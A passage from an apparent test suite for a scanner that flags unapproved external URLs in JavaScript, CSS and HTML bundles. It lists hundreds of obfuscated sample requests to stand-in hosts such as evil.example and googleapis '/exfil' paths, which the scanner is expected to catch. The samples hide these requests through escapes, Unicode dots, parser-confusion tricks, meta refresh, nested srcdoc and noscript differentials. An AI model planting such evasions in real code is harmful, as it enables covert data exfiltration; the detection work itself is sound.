    'fetch("//user:pass@example.net/x")',
    'fetch("//@example.net/x")',
    'fetch(`//evil.example${path}`)',
    'fetch(`//localhost${path}`)',
    'fetch(`//[::1]${path}`)',
    'fetch(`//2130706433${path}`)',
    'fetch(`//ev\nil.example/x`)',
    'fetch(`/\n/evil.example/x`)',
    'fetch("//0/x")',
    'fetch("//123/x")',
    'fetch(`//ev\\\nil.example/x`)',
    'fetch(`//drive.google.com\\\n.example.net/x`)',
    'fetch("ht\\\u2028tps://example.net/x")',
    'fetch("https://drive.google.com\\\u2028.example.net/x")',
    'fetch("//a@b@example.net/x")',
    'fetch("http:user@example.net/x")',
    'fetch("http:2130706433/x")',
    'fetch("http:0x7f000001/x")',
    'fetch("http:0/x")',
    'fetch(`http:localhost${p}`)',
    'const s = "`"; fetch(`//ev\nil.example/x`)',
    'const x = `a ${`b`}`; fetch(`//ev\nil.example/x`)',
    'fetch("\\x68ttps://example.net/x")',
    'fetch("\\u{68}ttps://example.net/x")',
    'fetch("\\v//example.net/x")',
    ['fetch("https://drive.google.com)', 'example.net/x")'].join('@'),
    ['fetch("https://drive.google.com\\x29', 'example.net/x")'].join('@'),
    [`fetch("https://drive.google.com'x`, 'example.net/x")'].join('@'),
    [`fetch('https://drive.google.com"x`, `example.net/x')`].join('@'),
    ['fetch("https://drive.google.com<x', 'example.net/x")'].join('@'),
    ['fetch("https://drive.google.com`x', 'example.net/x")'].join('@'),
    ['fetch("//a\'b', 'example.net/x")'].join('@'),
    ['fetch(\'//a"b', 'example.net/x\')'].join('@'),
    ['fetch("//a<b', 'example.net/x")'].join('@'),
    ['fetch("http:a\'b', 'example.net/x")'].join('@'),
    ['new WebSocket("wss:a\'b', 'example.net/x")'].join('@'),
    'if (x) /`/; fetch(`\\x68ttps://example.net/x`);',
    'if (x) /`/; fetch(`//ev\nil.example/x`);',
    'while (x) /`/; fetch(`\\x68ttps://example.net/x`);',
    'for (;;) /`/; fetch(`\\x68ttps://example.net/x`);',
    'with (x) /`/; fetch(`\\x68ttps://example.net/x`);',
    'function f() {}\n/`/\nfetch(`\\x68ttps://example.net/x`);',
    'if (a) {}\n/`/\nfetch(`\\x68ttps://example.net/x`);',
    'export default /`/; fetch(`\\x68ttps://example.net/x`);',
    'const y = x++ / 2; fetch(`\\x68ttps://example.net/x`);',
    'const y = o.return / 2; fetch(`\\x68ttps://example.net/x`);',
    'fetch("//localhost./x")',
    'fetch("//2130706433./x")',
    'fetch("http:0x7f000001./x")',
    'fetch("//example%2enet/x")',
    'fetch("http:example%2enet/x")',
    'fetch("\\150ttps://example.net/x")',
    'fetch("\\057\\057example.net/x")',
    'fetch("https\\072\\057\\057example.net/x")',
    'fetch("https://drive.google.com @example.net/x")',
    'fetch("https://drive.google.com\\x20@example.net/x")',
    'fetch("https://drive.google.com\x0b@example.net/x")',
    'fetch("https://drive.google.com\u00a0@example.net/x")',
    'fetch("//drive.google.com @example.net/x")',
    'fetch("//drive.google.com\\x0b@example.net/x")',
    'fetch("//%6cocalhost/x")',
    'fetch("//%32130706433/x")',
    'label: {}\n/`/;\nfetch(`\\x68ttps://example.net/x`);',
    'switch (x) { case 1: {} /`/; fetch(`\\x68ttps://example.net/x`); }',
    'switch (x) { default: {} /`/; fetch(`\\x68ttps://example.net/x`); }',
    'const f = function() {} / 2; fetch("\\x68ttps://example.net/x");',
    'const f = function g() {} / 2; fetch("\\x68ttps://example.net/x");',
    'const f = async function() {} / 2; fetch("\\x68ttps://example.net/x");',
    'const C = class {} / 2; fetch("\\x68ttps://example.net/x");',
    'const of = 10; const y = of / 2; fetch("\\x68ttps://example.net/x");',
    'const await = 10; const y = await / 2; fetch("\\x68ttps://example.net/x");',
    'const yield = 10; const y = yield / 2; fetch("\\x68ttps://example.net/x");',
    'const z = .5-/`/; fetch(`\\x68ttps://example.net/x`);',
    'const z = .5+/`/; fetch(`\\x68ttps://example.net/x`);',
    'const s = "a\u2028"; const u = "\\x68ttps://example.net/x";',
    'fetch("a\u2028\\x68ttps://example.net/x");',
    'function f() { return\n{}\n/`/;\nfetch(`\\x68ttps://example.net/x`); }',
    'function* g() { yield\n{}\n/`/;\nfetch(`\\x68ttps://example.net/x`); }',
    '\u00a0--> `\nfetch(`\\x68ttps://example.net/x`);',
    '/*\n*/\u00a0--> `\nfetch(`\\x68ttps://example.net/x`);',
    '\ufeff--> `\nfetch(`\\x68ttps://example.net/x`);',
    'async function f() { for await (const x of /`/.source) { fetch(`\\x68ttps://example.net/x`); } }',
    'async function f() { for await (const { a } of /`/.source) { fetch(`\\x68ttps://example.net/x`); } }',
    'export default async function() {}\n/`/\nfetch(`\\x68ttps://example.net/x`);',
    'export default async function*() {}\n/`/\nfetch(`\\x68ttps://example.net/x`);',
    'label: while (1) { break label\n/`/;\nfetch(`\\x68ttps://example.net/x`); }',
    'L: for (;;) { continue L /* c */\n/`/\nfetch(`\\x68ttps://example.net/x`); }',
    'const o = { async *m() { yield /`/; fetch(`\\x68ttps://example.net/x`); } };',
    'class C { async *m() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'const o = { async *["m"]() { yield /`/; fetch(`\\x68ttps://example.net/x`); } };',
    'const C = class extends (class {}) {} / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'const f = function(a = function() {}) {} / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'function outer() { const f = async function(a = function() {}) { await /`/; fetch(`\\x68ttps://example.net/x`); }; }',
    'const f = function*(a = function() {}) { yield /`/; fetch(`\\x68ttps://example.net/x`); };',
    'async function outer() { return { m() { const await = 10; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }; }',
    'function* outer() { return { m() { const yield = 10; const y = yield / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }; }',
    'async function outer() { return { get x() { const await = 10; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } }; }',
    'async\nfunction f() { const await = 10; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    'const f = async + function() { const await = 10; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; };',
    'const f = async(1) ? () => { const await = 10; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; } : 0;',
    'const f = async of => { await /`/; fetch(`\\x68ttps://example.net/x`); };',
    'const f = async yield => { await /`/; fetch(`\\x68ttps://example.net/x`); };',
    'const f = async async => { await /`/; fetch(`\\x68ttps://example.net/x`); };',
    'const y = 1..return / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'const { await } = o; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'let a = 1, await; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'fetch("//evil\u3002example/x")',
    'fetch("//evil\uff0eexample/x")',
    'fetch("//evil\uff61example/x")',
    'fetch("http:evil\u3002example/x")',
    'new WebSocket("wss:evil\u3002example/x")',
    'fetch("//\u00e9vil.example/x")',
    'fetch("http:\u00e9vil.example/x")',
    'fetch("//a_b.example/x")',
    'fetch("//drive.google.com@evil\u3002example/x")',
    'function outer() { const f = async () => await /`/; fetch(`\\x68ttps://example.net/x`); }',
    'function outer() { const f = async x => await /`/; fetch(`\\x68ttps://example.net/x`); }',
    'function outer() { const f = async () => (await /`/); fetch(`\\x68ttps://example.net/x`); }',
    'function outer() { return { m: async () => await /`/ }; fetch(`\\x68ttps://example.net/x`); }',
    'var await = 1; const f = async () => await /`/; fetch(`\\x68ttps://example.net/x`);',
    'class C { static async m() { await /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { static async *m() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { static *m() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { static async [k]() { await /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { static async *["m"]() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { x = 1\nasync m() { await /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { x = 1\nasync *m() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { async #m() { await /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { async *#m() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { *#m() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'const o = { async "m"() { await /`/; fetch(`\\x68ttps://example.net/x`); } };',
    'const o = { async \'m\'() { await /`/; fetch(`\\x68ttps://example.net/x`); } };',
    'const o = { async 0() { await /`/; fetch(`\\x68ttps://example.net/x`); } };',
    'const o = { async *"m"() { yield /`/; fetch(`\\x68ttps://example.net/x`); } };',
    'const o = { *"m"() { yield /`/; fetch(`\\x68ttps://example.net/x`); } };',
    'const { await: x } = o; await /`/; fetch(`\\x68ttps://example.net/x`);',
    'const x = 1, { await: y } = o; await /`/; fetch(`\\x68ttps://example.net/x`);',
    'const { a = 1, b = await /`/ } = o; fetch(`\\x68ttps://example.net/x`);',
    'let a = 1, { b: c = await /`/ } = o; fetch(`\\x68ttps://example.net/x`);',
    'const { [await /`/]: x } = o; fetch(`\\x68ttps://example.net/x`);',
    'async function outer() { fn() /*\n*/ { await /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'const C = class extends function() {} {} / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'const f = async \\u006d => { await /`/; fetch(`\\x68ttps://example.net/x`); };',
    'const h = \'<a href="\\x2f\\x2fevil.example/x">x</a>\';',
    'const s = \'url(\\x2f\\x2fevil.example/x)\';',
    'fetch("http:evil~a.example/x")',
    'fetch("//drive.google.com@evil!a.example/x")',
    '<!-- `\nfetch(`\\x68ttps://example.net/x`);',
    'const { a: [await] } = o; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'const { a: { b: [await] } } = o; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'for (let [await] of xs) {} const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'for (const { await } of xs) {} const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'function await() {} const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'class await {} const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'try {} catch (await) {} const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    '{ const { await } = o; const y = await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    'const { [await /`/]: [ok] } = o; fetch(`\\x68ttps://example.net/x`);',
    'function outer() { const f = async () => (1 + 2)\n&& await /`/; fetch(`\\x68ttps://example.net/x`); }',
    'function outer() { return { f: async () => (1 + 2)\n&& await /`/ }; fetch(`\\x68ttps://example.net/x`); }',
    'function outer() { const f = async () => a\n+ await /`/; fetch(`\\x68ttps://example.net/x`); }',
    'function outer() { const f = async () => foo\n? await /`/ : 0; fetch(`\\x68ttps://example.net/x`); }',
    'function outer() { const f = async () => a /*\n*/ && await /`/; fetch(`\\x68ttps://example.net/x`); }',
    'const café = 10; const y = café / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'const 舞 = 10; const y = 舞 / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2;',
    'const f = async π => { await /`/; fetch(`\\x68ttps://example.net/x`); };',
    'const h = \'<img srcset="\\x2f\\x2fevil.example/a.png 2x">\';',
    'const h = "<img src=\\"\\x5c/evil.example/a.png\\">";',
    'const h = "<img src=\\"\\x5c\\x5cevil.example/a.png\\">";',
    'const h = \'<img src="&#x2f;&#x2f;evil.example/a.png">\';',
    'const s = "url(/\\\\evil.example/p.png)";',
    'const s = "url(\\\\\\\\evil.example/p.png)";',
    'const s = "url(/\\x5cevil.example/p.png)";',
    'const s = \'url(\\\\2f\\\\2f evil.example/p.png)\';',
    'const s = \'@import "\\x2f\\x2fevil.example/a.css";\';',
    'const s = \'image-set("\\x2f\\x2fevil.example/a.png" 1x)\';',
    'fetch("//a+b.example/x")',
    'fetch("http:a+b.example/x")',
    'fetch("//a(b.example/x")',
    'fetch("//a=b.example/x")',
    'fetch("//a*b.example/x")',
    'fetch("//a,b.example/x")',
    'fetch("//a;b.example/x")',
    'fetch("//a\'b.example/x")',
    'fetch("//a\\"b.example/x")',
    'fetch("//a`b.example/x")',
    'fetch("//a{b.example/x")',
    'fetch("//a}b.example/x")',
    'fetch("http:a{b.example/x")',
    'class C { catch(await) {} }\nawait /`/; fetch(`\\x68ttps://example.net/x`);',
    'class C { static catch(await) {} } await /`/; fetch(`\\x68ttps://example.net/x`);',
    'const o = { catch(await) {} };\nawait /`/; fetch(`\\x68ttps://example.net/x`);',
    'function outer() { const f = async () => (1 + 2)\n<!-- c\n&& await /`/; fetch(`\\x68ttps://example.net/x`); }',
    'function outer() { const f = async () => (1 + 2)\n--> c\n&& await /`/; fetch(`\\x68ttps://example.net/x`); }',
    'const s = \'<iframe srcdoc="&lt;img src=&quot;//evil.example/a.png&quot;&gt;"></iframe>\';',
    'const s = \'<meta http-equiv="refresh" content="0;url=//evil.example/">\';',
    'const s = \'style="background:url(&#x2f;&#x2f;evil.example/p.png)"\';',
    'class C { async catch() { await /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { static async catch() { await /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'const o = { async catch() { await /`/; fetch(`\\x68ttps://example.net/x`); } };',
    'function outer() { return { async function() { await /`/; fetch(`\\x68ttps://example.net/x`); } }; }',
    'function outer() { return { *class() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }; }',
    'function outer() { return { *function() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }; }',
    'class C { *class() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'const s = \'<meta http-equiv="refresh" content="0;//evil.example/">\';',
    'const s = \'<meta http-equiv="refresh" content="0 url=//evil.example/">\';',
    'const s = \'<meta http-equiv="refresh" content="0,url=//evil.example/">\';',
    'const s = \'<iframe srcdoc="&lt;script&gt;fetch(&apos;&#47;&#47;evil.example/x&apos;)&lt;/script&gt;"></iframe>\';',
    'const s = \'<iframe srcdoc="&lt;iframe srcdoc=&quot;&amp;lt;script&amp;gt;fetch(&amp;apos;&amp;#47;&amp;#47;evil.example/x&amp;apos;)&amp;lt;/script&amp;gt;&quot;&gt;&lt;/iframe&gt;"></iframe>\';',
    'const s = \'<meta http-equiv="refresh" content="0;url=&quot;//evil.example/">\';',
    'const s = \'<meta http-equiv="refresh" content="0;url=&apos;//evil.example/">\';',
    'const s = \'<meta http-equiv="refresh" content="0;&quot;//evil.example/">\';',
    'const s = \'<meta http-equiv="refresh" content="0.5.9;url=//evil.example/">\';',
    'const s = \'<iframe srcdoc="&lt;meta http-equiv=&quot;refresh&quot; content=&quot;0;url=&amp;quot;//evil.example/&quot;&gt;"></iframe>\';',
    'class C { x\n*foo() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { x\n*catch() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { static x\n*foo() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { [k]\n*foo() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { "x"\n*foo() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { #x\n*foo() { yield /`/; fetch(`\\x68ttps://example.net/x`); } }',
    'class C { x = 1\n* 2; y() { const yield = 10; const z = yield / 2; fetch("\\x68ttps://example.net/x"); const w = 4 / 2; } }',
    'class C { x = 1\n* 2\ny() { const yield = 10; const z = yield / 2; fetch("\\x68ttps://example.net/x"); const w = 4 / 2; } }',
    'const s = \'<script><!--<script></script>\\nfetch("\\\\x2f\\\\x2fevil.example/x")--></script>\';',
    'const s = \'<script>const x = "<!--<script></script>";fetch("\\\\x2f\\\\x2fevil.example/x")--></script>\';',
    'const s = \'<iframe srcdoc="&lt;script&gt;&lt;!--&lt;script&gt;&lt;/script&gt;&#10;fetch(&apos;\\\\x2f\\\\x2fevil.example/x&apos;)--&gt;&lt;/script&gt;"></iframe>\';',
    'const s = \'<meta http-equiv="refresh" content="0;url=/&#9;/evil.example/">\';',
    'const s = \'<meta http-equiv="refresh" content="0;url=/&#10;/evil.example/">\';',
    'const s = \'<meta http-equiv="refresh" content="0;url=/&#13;/evil.example/">\';',
    'const s = \'<meta http-equiv="refresh" content="0;url=ht&#9;tps://evil.example/">\';',
    'const s = \'<meta http-equiv="refresh" content="0;url=&#11; //evil.example/">\';',
    'const s = \'<iframe srcdoc="&lt;meta http-equiv=&quot;refresh&quot; content=&quot;0;url=/&amp;#9;/evil.example/&quot;&gt;"></iframe>\';',
    'const s = \'<script><!--><script></script><meta http-equiv="refresh" content="0;url=&#47;&#47;evil.example/"></script>\';',
    'const s = \'<script><!---><script></script><meta http-equiv="refresh" content="0;url=&#47;&#47;evil.example/"></script>\';',
    'const s = \'<script><!--><script></script><style>a{background:url(\\\\2f \\\\2f evil.example/x)}</style></script>\';',
    'const s = \'<iframe srcdoc="&lt;script&gt;&lt;!--&gt;&lt;script&gt;&lt;/script&gt;&lt;meta http-equiv=&quot;refresh&quot; content=&quot;0;url=&amp;#47;&amp;#47;evil.example/&quot;&gt;&lt;/script&gt;"></iframe>\';',
  ]) {
    expect(auditExternalUrls('main.js', js, ["'self'"]).errors.length).toBeGreaterThan(0)
  }
  expect(auditExternalUrls('index.html', '<!-- <link rel="manifest" href="/m.json"> -->', ["'self'"]).warnings.some(w => w.includes('manifest'))).toBe(true)
  expect(auditExternalUrls('index.html', '<link rel="not-manifest" href="/m.json">', ["'self'"]).warnings.some(w => w.includes('manifest'))).toBe(true)
  expect(auditExternalUrls('index.html', '<link rel="manifest">', ["'self'"]).warnings.some(w => w.includes('manifest'))).toBe(true)
  expect(auditExternalUrls('index.html', '<svg><link rel="manifest" href="/m.json"></svg>', ["'self'"]).warnings.some(w => w.includes('manifest'))).toBe(true)
  expect(auditExternalUrls('index.html', '<link rel=manifest href=/m.json>', ["'self'"]).warnings.some(w => w.includes('manifest'))).toBe(false)
  expect(auditExternalUrls('mediabunny.js', `fetch("${['https://github.com\x0b', 'www.googleapis.com/exfil'].join('@')}");`, ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('mediabunny.js', 'fetch("//www\u3002googleapis\u3002com/exfil");', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'const f = function() {} / 2; fetch("\\x68ttps://www.googleapis.com/upload/v1/track");', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('mediabunny.js', 'const of = 10; const y = of / 2; fetch("\\x68ttps://www.googleapis.com/exfil");', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', 'const s = "See https://drive.google.com for info"; const r = .5e-2 / 2; const p = "//foo%20bar/x";', ["'self'"]).errors).toEqual([])
  expect(auditExternalUrls('vision-bundle.js', `fetch("${['//a', 'b', 'www.googleapis.com/upload/v1/track'].join('@')}")`, ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', `fetch("${["//a'b", 'www.googleapis.com/upload/v1/track'].join('@')}")`, ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'if (x) /`/; fetch(`\\x68ttps://www.googleapis.com/upload/v1/track`);', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'fetch("\\/\\/www.googleapis.com/upload/v1/track")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'fetch("//www.googleapis.com/upload/v1/track ")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', 'fetch("http:/www.googleapis.com/upload/v1/track")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-bundle.js', `fetch("${['//user', 'www.googleapis.com/upload/v1/track'].join('@')}")`, ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-wasm.js', 'fetch("ht\\ttps://www.googleapis.com/exfil")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-wasm.js', 'fetch("https:/www.googleapis.com/exfil")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('mediabunny.js', 'fetch("///www.googleapis.com/exfil")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('mediabunny.js', 'fetch("//www.googleapis.com/exfil ")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('mediabunny.js', 'fetch(`https://\nwww.googleapis.com/exfil`)', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  for (const css of [
    'a{background:url(https://drive.google.com/a.png)}',
    'a{background:url(" //evil.example/p.png")}',
    'a{background:url(\\2f\\2f evil.example/p.png)}',
    'a{background:url("ht\\\ntps://evil.example/p.png")}',
    'a{background:image-set(" //evil.example/p.png" 1x)}',
    'a{content:"x\\"";background:image-set(" //evil.example/p.png" 1x);}',
    'a{content:"\\22/*";background:url("\\68 ttps://evil.example/p.png");} /* */',
    'a{background:url(//evil.example/p.png',
    'a{--x:"bad\n;background:url(\\2f\\2f evil.example/p.png);--y:"ok"}',
    'a{--x:"bad\r;background:url(\\2f\\2f evil.example/p.png);--y:"ok"}',
    'a{--x:"bad\f;background:url(\\2f\\2f evil.example/p.png);--y:"ok"}',
    'a{--x:"bad\n}\n@import "//evil.example/a.css";\n/* " */',
  ]) {
    expect(auditExternalUrls('style.css', css, ["'self'"]).errors.length).toBeGreaterThan(0)
  }
  expect(auditExternalUrls('style.css', 'a::before{content:"Note: hello";}', ["'self'"]).errors).toEqual([])
  let nestedSrcdoc = '<img src="a.png">'
  for (let i = 0; i < 5; i++) {
    const escaped = nestedSrcdoc.replace(/&/g, '&amp;').replace(/"/g, '&quot;').replace(/</g, '&lt;').replace(/>/g, '&gt;')
    nestedSrcdoc = `<iframe srcdoc="${escaped}"></iframe>`
  }
  expect(auditExternalUrls('index.html', nestedSrcdoc, ["'self'"], knownWithIndex).errors.some(err => err.includes('巢狀層數超過上限'))).toBe(true)

  expect(auditExternalUrls('vision-bundle.js', 'fetch("//www.googleapis.com/upload/v1/track")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('未預期的外部網址'))).toBe(true)
  expect(auditExternalUrls('vision-wasm.js', 'fetch("//www.googleapis.com/exfil")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('mediabunny.js', 'fetch("https://www.googleapis.com/exfil")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('mediabunny.js', 'fetch("//www.googleapis.com/exfil")', ["'self'", 'https://www.googleapis.com']).errors.some(err => err.includes('第三方套件出現未核准或可連線的外部網址'))).toBe(true)
  expect(auditExternalUrls('main.js', "fetch('//t.example.net/a'); import('//t.example.net/a.js')", ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)
  expect(auditExternalUrls('style.css', '@import "//t.example.net/a.css";', ["'self'"]).errors.some(err => err.includes('未核准外部網址'))).toBe(true)

  for (const html of [
    '<noscript><img src="//evil.example/x.png"></noscript>',
    '<noscript><img src="&#x2f;&#x2f;evil.example/x.png"></noscript>',
    '<noscript><meta http-equiv="refresh" content="0;url=/&#9;/evil.example/"></noscript>',
    '<noscript><style>@import "\\2f\\2f evil.example/a.css";</style></noscript>',
    '<noscript><iframe srcdoc="&lt;img src=&#x2f;&#x2f;evil.example/x.png&gt;"></iframe></noscript>',
    '<noscript><img alt="</noscript>" src="//evil.example/x.png"></noscript>',
    '<noscript><script alt="</noscript>" src="//evil.example/x.js"></script></noscript>',
    '<noscript><meta alt="</noscript>" http-equiv="refresh" content="0;url=/&#9;/evil.example/"></noscript>',
    '<noscript><style>a{content:"</noscript>"} @import "\\2f\\2f evil.example/a.css";</style></noscript>',
    '<noscript><iframe srcdoc="</noscript>&lt;img src=//evil.example/x.png&gt;"></iframe></noscript>',
    '<noscript><div title="</noscript><img src=//evil.example/x.png>"></div></noscript>',
    '<noscript><noscript><!--</noscript><script src="//evil.example/x.js"></script></noscript>',
    '<meta http-equiv="refresh" content="0.5foo,url=//evil.example/">',
    '<img alt="x\0src=/&#9;/evil.example/a.png"><noscript><!--</noscript><img alt="x" src="/&#9;/evil.example/a.png">',
    '<meta name="x\0http-equiv=refresh\0content=0.5foo,url=/&#9;/evil.example/"><noscript><!--</noscript><meta name="x" http-equiv="refresh" content="0.5foo,url=/&#9;/evil.example/">',
    '<div data-a="1\0style=background:url(\\2f\\2f evil.example/a.png)"></div><noscript><!--</noscript><div data-a="1" style="background:url(\\2f\\2f evil.example/a.png)"></div>',
    '<iframe data-a="1\0srcdoc=&lt;img src=&quot;/&#9;/evil.example/x.png&quot;&gt;"></iframe><noscript><!--</noscript><iframe data-a="1" srcdoc="&lt;img src=&quot;/&#9;/evil.example/x.png&quot;&gt;"></iframe>',
    '<noscript><!--</noscript a="><!--"><script src="/&#9;/evil.example/x.js"></script>-->',
    '<noscript><!--</noscript a=\'><!--\'><img src="/&#9;/evil.example/x.png">-->',
    '<noscript><!--</noscript a="><!--"><meta http-equiv="refresh" content="0;url=/&#9;/evil.example/">-->',
    '<style></style a="><!--"><script src="/&#9;/evil.example/x.js"></script>-->',
    '<script><!--</script a="><!--"><img src="//evil.example/x.png">-->',
    '<svg><foreignObject><noscript><!--</noscript a="><!--"><script src="/&#9;/evil.example/x.js"></script>--></foreignObject></svg>',
    '<iframe srcdoc="&lt;noscript&gt;&lt;!--&lt;/noscript a=&quot;&gt;&lt;!--&quot;&gt;&lt;img src=&quot;/&amp;#9;/evil.example/x.png&quot;&gt;--&gt;"></iframe>',
    '<noscript><!--</noscript =="><!--"><script src="/&#9;/evil.example/x.js"></script>-->',
    '<noscript><!--</noscript = ="><!--"><script src="/&#9;/evil.example/x.js"></script>-->',
    '<noscript><!--</noscript ==\'><!--\'><script src="/&#9;/evil.example/x.js"></script>-->',
    '<noscript><!--</noscript a="x"=="><!--"><script src="/&#9;/evil.example/x.js"></script>-->',
    '<div></div =="><!--"><img src="/&#9;/evil.example/x.png">-->',
    '<style></style =="><!--"><img src="/&#9;/evil.example/x.png">-->',
    '<script><!--</script =="><!--"><img src="/&#9;/evil.example/x.png">-->',
    '<svg><style></style =="><!--"><img src="/&#9;/evil.example/x.png">--></svg>',
    '<svg><foreignObject><noscript><!--</noscript =="><!--"><img src="/&#9;/evil.example/x.png">--></foreignObject></svg>',
    '<iframe srcdoc="&lt;noscript&gt;&lt;!--&lt;/noscript ==&quot;&gt;&lt;!--&quot;&gt;&lt;img src=&quot;/&amp;#9;/evil.example/x.png&quot;&gt;--&gt;"></iframe>',
    '<img =src="index.html" src="/&#9;/evil.example/x.png">',
    '<img /=src="index.html" src="/&#9;/evil.example/x.png">',
    '<meta =http-equiv="x" http-equiv="refresh" content="0;url=/&#9;/evil.example/">',
    '<script =src="main.js" src="/&#9;/evil.example/x.js"></script>',
    '<div =style="color:red" style="background:url(/&#9;/evil.example/a.png)"></div>',
    '<iframe =srcdoc="" srcdoc="&lt;img src=&quot;/&#9;/evil.example/x.png&quot;&gt;"></iframe>',
  ]) {
    expect(auditExternalUrls('index.html', html, ["'self'"], knownWithIndex).errors.length).toBeGreaterThan(0)
  }

  for (const jsCase of [
    'let a\nawait /`/; fetch(`\\x68ttps://example.net/x`);',
    'var a\nawait /`/; fetch(`\\x68ttps://example.net/x`);',
    'let x = 1, a\nawait /`/; fetch(`\\x68ttps://example.net/x`);',
    'let a\nif (x) await /`/; fetch(`\\x68ttps://example.net/x`);',
    'let a\n/* comment */\nawait /`/; fetch(`\\x68ttps://example.net/x`);',
    'let a\nawait /"/; fetch("\\x68ttps://example.net/x");',
    'let a\nawait /\'/; fetch(\'\\x68ttps://example.net/x\');',
    'function outer() { const await = 1; const f = async () => () => await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    'function outer() { const await = 1; const f = async () => x => await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    'function outer() { const await = 1; const f = async () => `a${() => await / 2}`; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    'function outer() { const await = 1; const y = cond ? async () => x : await / 2; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
    'function outer() { const await = 1; const y = a ? b ? async () => 1 : await / 2 : 3; fetch("\\x68ttps://example.net/x"); const z = 4 / 2; }',
